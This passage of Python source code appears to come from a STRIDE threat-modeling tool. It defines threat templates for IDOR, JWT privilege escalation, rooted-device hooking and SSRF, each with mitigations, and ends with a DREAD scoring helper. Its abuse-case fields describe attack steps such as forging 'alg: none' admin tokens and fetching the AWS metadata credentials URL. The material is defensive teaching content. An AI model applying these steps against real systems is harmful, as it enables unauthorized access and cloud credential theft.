                "what_happened": "Someone flooded your job queue with fake tasks, so real tasks couldn't get processed.",
                "why_care": "Legitimate work like sending emails or processing payments gets stuck behind millions of fake jobs.",
                "how_abused": "If the queue doesn't require authentication, anyone can publish messages to it.",
                "how_fix": "Require authentication to publish to the queue. Set a maximum queue size and reject messages when it's full."
            }
        },
        "internal_service": {
            "name": "Cascading service failure",
            "description": "Single service failure cascades to take down dependent internal services due to lack of circuit breakers.",
            "business_impact": "Total system outage, revenue loss during downtime.",
            "technical_impact": "Thread pool starvation, timeout cascade, retry storm.",
            "mitigation": "Implement circuit breakers (Hystrix/Resilience4j), set explicit timeouts on all service calls, implement bulkhead isolation, use async communication where possible.",
            "abuse_case": "Attacker slows one internal service, causing all dependent services to exhaust thread pools waiting for responses.",
            "security_requirement": "All inter-service calls SHALL have a maximum timeout of 5 seconds. Circuit breakers SHALL trip after 50% failure rate over 10 seconds.",
            "cwe_id": "CWE-703",
            "owasp_category": "A04:2021 - Insecure Design",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "One service slowed down and caused all the other services that depend on it to also fail.",
                "why_care": "Your whole platform goes down because of one component having problems.",
                "how_abused": "Make one critical service slow or unresponsive — all dependent services pile up waiting for it until they all fail.",
                "how_fix": "Use circuit breakers that automatically stop calling a failing service. Set time limits on all service calls."
            }
        }
    },
    STRIDECategory.ELEVATION_OF_PRIVILEGE: {
        "api": {
            "name": "Broken object-level authorization (IDOR)",
            "description": "API endpoints don't verify that the authenticated user has permission to access the specific resource.",
            "business_impact": "Unauthorized access to all user data, privacy breach, regulatory violations.",
            "technical_impact": "IDOR, BOLA, missing authorization checks.",
            "mitigation": "Implement authorization checks on every endpoint that accesses user-specific data. Use UUIDs instead of sequential IDs to reduce guessability.",
            "abuse_case": "Authenticated user changes /api/invoices/1001 to /api/invoices/1002 and accesses another user's invoice.",
            "security_requirement": "Every data retrieval endpoint SHALL verify the authenticated user has explicit permission to access the requested resource.",
            "cwe_id": "CWE-639",
            "owasp_category": "A01:2021 - Broken Access Control",
            "likelihood": "high",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "A user accessed records belonging to other users by changing a number in the URL.",
                "why_care": "Any logged-in user can read, edit, or delete data belonging to every other user.",
                "how_abused": "Log in, find a URL like /orders/1001, change it to /orders/1002, and see someone else's order.",
                "how_fix": "For every data request, check on the server: does the logged-in user own this record? If not, return 403 Forbidden."
            }
        },
        "auth_service": {
            "name": "Privilege escalation via authentication bypass",
            "description": "Attacker exploits weaknesses in the authentication service to gain elevated privileges.",
            "business_impact": "Admin account compromise, full system takeover.",
            "technical_impact": "JWT algorithm confusion, role manipulation in token payload, password reset account takeover.",
            "mitigation": "Validate JWT algorithm explicitly (reject 'alg: none'), store roles server-side not in JWT payload, use signed token claims for roles.",
            "abuse_case": "Attacker changes role: 'admin' in a JWT payload and re-signs with 'none' algorithm to bypass verification.",
            "security_requirement": "JWT tokens SHALL explicitly validate the signing algorithm. User roles SHALL be fetched from the database on each request, not from the token payload.",
            "cwe_id": "CWE-269",
            "owasp_category": "A07:2021 - Identification and Authentication Failures",
            "likelihood": "medium",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "Someone tricked the system into thinking they have admin permissions.",
                "why_care": "The attacker has full control of your application — they can access everything, delete data, or lock out real admins.",
                "how_abused": "Decode a JWT token (it's just base64), change 'role: user' to 'role: admin', and see if the system accepts it.",
                "how_fix": "Never trust the role inside a JWT token. Always look up the user's current role from the database for every request."
            }
        },
        "mobile_app": {
            "name": "Root/jailbreak-based privilege escalation",
            "description": "App runs on a rooted/jailbroken device, allowing attackers to bypass security controls.",
            "business_impact": "Security control bypass, credential extraction, app logic manipulation.",
            "technical_impact": "Root detection bypass, Frida hooking, SSL unpinning.",
            "mitigation": "Implement root/jailbreak detection, use integrity attestation APIs, refuse to run in insecure environments for high-risk operations.",
            "abuse_case": "Attacker uses Frida on a rooted phone to hook the authentication function and bypass it.",
            "security_requirement": "The app SHALL detect rooted/jailbroken devices and restrict high-risk operations (payments, data export) on compromised devices.",
            "cwe_id": "CWE-272",
            "owasp_category": "M8: Security Misconfiguration",
            "likelihood": "medium",
            "risk_level": RiskLevel.HIGH,
            "beginner": {
                "what_happened": "Someone used a hacked phone that removes normal security restrictions to bypass your app's protections.",
                "why_care": "On a rooted device, apps can read each other's data, disable security checks, and bypass payment validation.",
                "how_abused": "Use a rooted Android or jailbroken iPhone to install tools that intercept and modify your app's behavior in real time.",
                "how_fix": "Check if the device is rooted at app startup. Block or limit sensitive features on compromised devices."
            }
        },
        "internal_service": {
            "name": "Internal service SSRF to privilege escalation",
            "description": "Server-side request forgery allows attackers to reach internal services with elevated trust levels.",
            "business_impact": "Access to internal admin interfaces, cloud metadata service exploitation (AWS IMDSv1).",
            "technical_impact": "SSRF to cloud metadata, internal admin API access, internal network scanning.",
            "mitigation": "Use AWS IMDSv2 (token-required), block requests to 169.254.169.254, implement URL allow-lists for all outbound server requests.",
            "abuse_case": "Attacker exploits SSRF to fetch http://169.254.169.254/latest/meta-data/iam/security-credentials/ and gets temporary AWS admin credentials.",
            "security_requirement": "Metadata service endpoints SHALL be blocked from application servers. IMDSv2 SHALL be enforced. All outbound URLs SHALL be validated against an allow-list.",
            "cwe_id": "CWE-918",
            "owasp_category": "A10:2021 - Server-Side Request Forgery",
            "likelihood": "medium",
            "risk_level": RiskLevel.CRITICAL,
            "beginner": {
                "what_happened": "An attacker tricked your server into fetching AWS credentials from a special internal URL.",
                "why_care": "They now have admin-level AWS access and can control your entire cloud infrastructure.",
                "how_abused": "Submit http://169.254.169.254/latest/meta-data/ as a URL input — your server fetches it and the attacker gets back AWS keys.",
                "how_fix": "Block the metadata IP address (169.254.169.254) at the network level. Enable IMDSv2 which requires a token that attackers can't forge."
            }
        }
    }
}

def get_applicable_categories(component_type: str) -> list[STRIDECategory]:
    return STRIDE_MATRIX.get(component_type, list(STRIDECategory))

def get_threat_template(category: STRIDECategory, component_type: str) -> Optional[dict]:
    cat_templates = THREAT_TEMPLATES.get(category, {})
    return cat_templates.get(component_type)

def calculate_dread_score(risk_level: RiskLevel, likelihood: str) -> float:
    damage = {"critical": 10, "high": 8, "medium": 5, "low": 3, "info": 1}[risk_level.value]
    repro = {"high": 9, "medium": 6, "low": 3}.get(likelihood, 6)
    exploit = {"high": 8, "medium": 5, "low": 2}.get(likelihood, 5)
    affected = {"critical": 9, "high": 7, "medium": 5, "low": 3, "info": 1}[risk_level.value]
    discov = {"high": 8, "medium": 5, "low": 2}.get(likelihood, 5)
    return round((damage + repro + exploit + affected + discov) / 5, 1)
